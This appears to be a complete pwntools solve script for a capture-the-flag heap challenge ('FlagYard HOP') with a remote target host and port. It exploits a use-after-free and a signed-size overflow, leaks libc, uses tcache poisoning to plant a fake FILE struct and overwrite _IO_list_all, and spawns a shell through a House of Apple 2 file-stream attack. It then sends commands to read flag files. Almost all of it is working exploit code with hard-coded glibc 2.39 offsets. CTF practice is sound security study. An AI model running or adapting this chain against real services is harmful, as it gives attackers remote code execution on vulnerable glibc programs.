#!/usr/bin/env python3
"""FlagYard HOP (pwn) — glibc 2.39 tcache UAF + House of Apple 2 FSOP.

Bugs in `chall`:
  * free_robot() frees the name chunk but never clears the pointer -> UAF.
  * edit_robot() signed-compares the new size -> negative size = heap overflow.
Vuln is enough to leak libc (unsorted bin) and do safe-linked tcache
poisoning.  We allocate a fake FILE struct in libc .bss, point
_IO_list_all at it, then exit -> system("  sh").

Usage:
  python3 solve.py            # local
  python3 solve.py remote tcp.flagyard.com 14835
"""
import os
import re
import sys
import time

from pwn import *

context.arch = "amd64"
context.log_level = "warning"

HERE = os.path.dirname(os.path.abspath(__file__))
EX = os.path.join(HERE, "extracted")
BIN = os.path.join(EX, "chall")
LOADER = os.path.join(EX, "ld-linux-x86-64.so.2")

# offsets for the bundled Ubuntu GLIBC 2.39-0ubuntu8.7
OFF_UNSORTED = 0x203B20      # main_arena+0x60, unsorted bin fd
OFF_IO_LIST_ALL = 0x2044C0
OFF_WFILE_JUMPS = 0x202228
OFF_SYSTEM = 0x58750
FAKE_BSS = 0x210000          # quiet, writable libc .bss region

REMOTE = len(sys.argv) > 1 and sys.argv[1] == "remote"
HOST = sys.argv[2] if REMOTE else None
PORT = int(sys.argv[3]) if REMOTE else None


class Exploit:
    def __init__(self, io):
        self.io = io
        self.count = 0

    def make(self, size, name):
        io = self.io
        io.sendlineafter(b">>> ", b"1")
        io.sendlineafter(b"Name size: ", str(size).encode())
        io.sendlineafter(b"Name: ", name)
        io.sendlineafter(b"Age: ", b"1")
        io.recvuntil(b"Robot built successfully!")
        idx = self.count
        self.count += 1
        return idx

    def show(self, idx):
        io = self.io
        io.sendlineafter(b">>> ", b"2")
        io.sendlineafter(b"Index: ", str(idx).encode())
        io.recvuntil(b"Name: ")
        return io.recvuntil(b"\nAge: ")[:-len(b"\nAge: ")]

    def free(self, idx):
        io = self.io
        io.sendlineafter(b">>> ", b"4")
        io.sendlineafter(b"Index: ", str(idx).encode())

    def edit(self, idx, size, data):
        io = self.io
        io.sendlineafter(b">>> ", b"3")
        io.sendlineafter(b"Index: ", str(idx).encode())
        io.sendlineafter(b"New name size: ", str(size).encode())
        io.sendlineafter(b"New name: ", data)
        io.recvuntil(b"Name updated.")

    @staticmethod
    def ptr(raw):
        # %s stops at the first NUL; heap/tcache keys are 5-6 bytes
        if len(raw) < 5:
            return None
        return u64(raw.ljust(8, b"\0"))

    def arb_write(self, size, target, payload):
        """tcache-poison -> malloc(size) returns `target`, then writes payload.

        payload must be at most size-2 bytes so read_input() consumes the
        trailing newline instead of leaving it for the Age prompt.
        """
        assert len(payload) <= size - 2
        a = self.make(size, b"A" * 8)
        self.free(a)
        key = self.ptr(self.show(a))
        if not key or key < 0x1000:
            return False
        b = self.make(size, b"B" * 8)     # gets chunk A back
        c = self.make(size, b"C" * 8)     # fresh chunk B
        self.free(c)
        self.free(b)                      # tcache: A(head,key known) -> B
        self.edit(a, size, p64((key ^ target) & 0xFFFFFFFFFFFFFFFF))
        self.make(size, b"D" * 8)         # pop A
        self.make(size, payload)          # pop target, write payload
        return True


def attempt():
    if REMOTE:
        io = remote(HOST, PORT)
    else:
        io = process([LOADER, "--library-path", EX, BIN], cwd=EX)
    e = Exploit(io)

    # ---- libc leak: unsorted bin (allocate a guard so no top-coalesce) ----
    big = e.make(0x500, b"BIG")
    e.make(0x10, b"GUARD")
    e.free(big)
    leak = e.ptr(e.show(big))
    if not leak:
        io.close()
        raise ValueError("libc leak failed")
    libc = leak - OFF_UNSORTED
    if libc & 0xFFF:
        io.close()
        raise ValueError(f"bad libc base {libc:#x}")
    log.warning(f"libc base: {libc:#x}")

    T = libc + FAKE_BSS
    wide = T + 0x100
    wvt = T + 0x200
    lock = T + 0x300

    fake = bytearray(0x300)
    fake[0x00:0x08] = b"  sh\x00\x00\x00\x00"     # command for system(fp)
    fake[0x28:0x30] = p64(1)                      # _IO_write_ptr > _IO_write_base
    fake[0x88:0x90] = p64(lock)                   # _lock
    fake[0xA0:0xA8] = p64(wide)                   # _wide_data
    fake[0xD8:0xE0] = p64(libc + OFF_WFILE_JUMPS) # vtable
    fake[0x100 + 0x18:0x100 + 0x20] = p64(0)      # wide _IO_write_base
    fake[0x100 + 0x30:0x100 + 0x38] = p64(0)      # wide _IO_buf_base
    fake[0x100 + 0xE0:0x100 + 0xE8] = p64(wvt)    # wide_vtable
    fake[0x200 + 0x68:0x200 + 0x70] = p64(libc + OFF_SYSTEM)  # __doallocate

    if not e.arb_write(0x300, T, bytes(fake[:0x2FE])):
        io.close()
        raise ValueError("fake FILE tcache poison failed")
    log.warning("fake FILE planted")

    done = False
    for size in (0x18, 0x20, 0x28, 0x30):
        if e.arb_write(size, libc + OFF_IO_LIST_ALL, p64(T)):
            done = True
            log.warning(f"_IO_list_all overwritten (size {size:#x})")
            break
    if not done:
        io.close()
        raise ValueError("_IO_list_all tcache poison failed")

    # ---- exit -> _IO_flush_all -> House of Apple 2 -> system("  sh") ----
    io.sendlineafter(b">>> ", b"5")
    time.sleep(0.4)
    io.sendline(b"cat /flag 2>/dev/null; cat flag 2>/dev/null; "
                b"cat /flag.txt 2>/dev/null; cat /root/flag* 2>/dev/null; "
                b"ls -la / 2>/dev/null; ls -la . 2>/dev/null; echo __END__")
    data = io.recvrepeat(3)
    io.close()
    return data


def main():
    last = b""
    for i in range(12):
        try:
            last = attempt()
        except Exception as ex:
            log.warning(f"attempt {i}: {ex!r}")
            continue
        m = re.search(rb"(FlagY\{[^}]+\}|[A-Za-z0-9_]*CTF\{[^}]+\})", last)
        if m:
            print(f"[+] FLAG: {m.group(1).decode()}")
            return
        if b"__END__" in last:
            log.warning("shell reached but no flag pattern in output")
        log.warning(f"attempt {i}: no flag, output tail: {last[-200:]!r}")
    print("[-] failed; last output:")
    print(last.decode("latin1", "replace"))
    sys.exit(1)


if __name__ == "__main__":
    main()
